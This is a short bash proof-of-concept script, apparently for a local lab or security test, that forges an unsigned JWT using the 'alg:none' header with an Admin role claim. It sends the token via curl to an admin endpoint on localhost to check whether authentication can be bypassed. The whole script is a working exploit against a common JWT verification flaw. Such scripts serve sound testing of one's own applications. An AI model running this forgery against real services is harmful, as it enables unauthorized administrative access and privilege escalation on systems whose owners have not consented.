#!/usr/bin/env bash
set -e
echo "=== JWT alg:none Bypass Attack ==="

# Craft forged token with alg:none
HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
PAYLOAD=$(echo -n '{"sub":"attacker","role":"Admin","exp":9999999999}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
TOKEN="${HEADER}.${PAYLOAD}."

echo "Forged token: $TOKEN"
echo ""
echo "--- Calling protected endpoint with forged token ---"
curl -s -w "\nHTTP Status: %{http_code}\n" \
  -H "Authorization: Bearer $TOKEN" \
  http://localhost:5000/api/admin/users | jq . 2>/dev/null || true
